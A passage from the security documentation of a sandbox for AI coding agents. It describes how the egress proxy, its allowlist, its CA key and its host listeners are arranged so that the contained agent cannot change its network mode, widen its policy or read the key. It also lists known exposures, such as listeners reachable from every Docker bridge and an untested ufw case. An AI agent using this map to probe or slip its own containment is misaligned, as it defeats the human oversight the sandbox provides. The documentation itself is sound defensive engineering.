    request as coming from `127.0.0.1`, so a service can't tell sandboxes, or
    other clients in the VM, apart, and must authenticate on its own. Local
    Ollama has no authentication. Use firewall mode when a session must reach
    a service that other sandboxes must not.
  - **The optional firewall.** By default (Colima's containment is verified
    by `scripts/e2e-colima.py`) the sandbox gets no network
    capabilities, and its firewall step only revokes the one-shot `sudo` rule.
    The decision comes from the read-only session input written by the host,
    never from the environment, so the agent cannot choose it.
- **The port is open to the host.** The sidecar publishes its proxy on exactly
  one host address: `127.0.0.1`, or on Docker Engine the default bridge's
  gateway (for example `172.17.0.1`). Any process on the host can use it, and so
  can any container that can reach that address (on Apple `container`, every
  container that resolves the localhost alias; on rootless Podman, every
  container whose pasta network forwards the port). Those clients get only what
  `egress.toml` allows, and the sidecar CA is never given to them. Squid's
  `client` log field is therefore the runtime's port forwarder, not a sandbox
  (on rootless Podman it is the host's LAN address), and the session-end denial
  count covers every client.
- **Docker Engine: gateway listeners compared with `linux-bridge-forwarder`.**
  Firewall mode reaches a host-loopback service on Docker Engine through a
  shared project-sandbox forwarder bound to the `docker0` gateway, one per
  service port. Before share-local-service-forwarders this was a per-session
  `socat`, with the same exposure and a single session's lifetime. Sidecar mode
  adds two listeners on the same address:

  | Listener | Bound to | Lifetime | Who can connect | Reaches |
  |---|---|---|---|---|
  | `linux-bridge-forwarder` (firewall mode; Ollama, agent proxy in both modes) | `<gateway>:<service port>` | the union of the sessions that use it, plus about one poll interval (2s) | every container on any Docker bridge | the service on host loopback (one recorded loopback address), unfiltered |
  | Sidecar publish | `<gateway>:3129` | until `project-sandbox-egress down` | every container on any Docker bridge | Squid: only what `egress.toml` allows |
  | Parent forwarder (loopback parent only) | `<gateway>:<free port>` | the sidecar's | the sidecar's bridge address only; every other peer is closed before any upstream connection | the parent on `127.0.0.1:<parent port>` |

  A host listener on a bridge gateway is reachable from containers on every
  bridge, because traffic to a host address takes the host's INPUT path, which
  Docker's inter-bridge isolation does not filter. The sidecar publish is
  therefore exposed like a `linux-bridge-forwarder` listener, but longer-lived, and
  it grants less: a hostname-filtered proxy instead of a raw service. Source
  addresses are preserved on this path, so the forwarder's peer check reliably
  tells the sidecar apart from other containers. The forwarder connects only to
  host loopback on the parent's port, and sandboxes have no firewall rule for
  its port. A host firewall such as ufw may block these listeners; that case is
  untested.
- **One policy, out of reach.** The only policy is
  `$XDG_CONFIG_HOME/project-sandbox/egress.toml`. It and the sidecar state
  directory `$XDG_STATE_HOME/project-sandbox/egress/` (which holds the CA key)
  must lie outside the project, the worktree, `.git`/`.jj` and every `--mount`
  source. This is checked after resolving symlinks at every launch, so the
  agent can neither widen the policy nor read the key. Rendered Squid config
  lives in the state directory, never in the project. The built-in Anthropic
  and OpenAI hosts are always allowed. A hand edit of `egress.toml` applies to running sandboxes
  at the next launch, `reload` or `allow` edit; that is intended.
- **Squid policy.** Squid refuses IP-literal destinations, CONNECTs to ports
  other than 443, tunnels whose TLS SNI is missing or differs from the CONNECT
  host, and non-TLS tunnels. In direct mode it also refuses names that resolve
  to private, loopback, link-local or metadata addresses, or into
  `203.0.113.0/24` (Apple `container`'s localhost alias, which leads to the
  Mac's loopback). These denials happen
  before any upstream connection is made.
- **Sidecar CA.** One CA per runtime (EC P-256, `pathlen:0`, critical name
  constraints, at most 30 days). It is constrained to `github.com` when the
  Copilot profile intercepts `api.github.com` (Squid mimics `*.github.com`, so
  it can't be narrower) and to the reserved name `invalid` otherwise, in which
  case it isn't mounted into sandboxes at all. The private key (0600 in a 0700
  directory, written with `O_EXCL | O_NOFOLLOW`) is mounted into the sidecar
  only and deleted by `project-sandbox-egress down`. Only the public
  certificate reaches a sandbox, through a read-only per-session mount, and is
  never baked into an image. Launches refuse to start once an intercepting CA
  has expired. See [The sidecar CA](egress-sidecar.md#the-sidecar-ca).
- **GitHub.** Repository hosts cannot be allowlisted in this mode. The Copilot
  profile admits only `/copilot_internal/` on `api.github.com`. Copilot CLI
  telemetry and its update check are blocked.
- **Parent proxy.** With `[egress.upstream] url`, the sidecar's policy is
  hostname-only. The parent may reach intranet hosts, so the allowlist is the
  only barrier to them. The upstream CA (`ca_cert`) is installed into each
  sandbox's trust at start, not baked into its image. On Apple `container` the
  relay to a remote parent is a host process that persists while the sidecar
  is up and listens on `127.0.0.1` only. A parent on host loopback is never
  reachable from sandboxes: on rootless Podman only the sidecar's pasta network
  forwards its port; on Docker Engine only the sidecar passes the parent
  forwarder's peer check.
- **Rootless Docker** is rejected in sidecar mode before any container work.
- **Restarts.** `down` and `restart` do not check for users: running sidecar
  sandboxes lose their connections and fail closed.
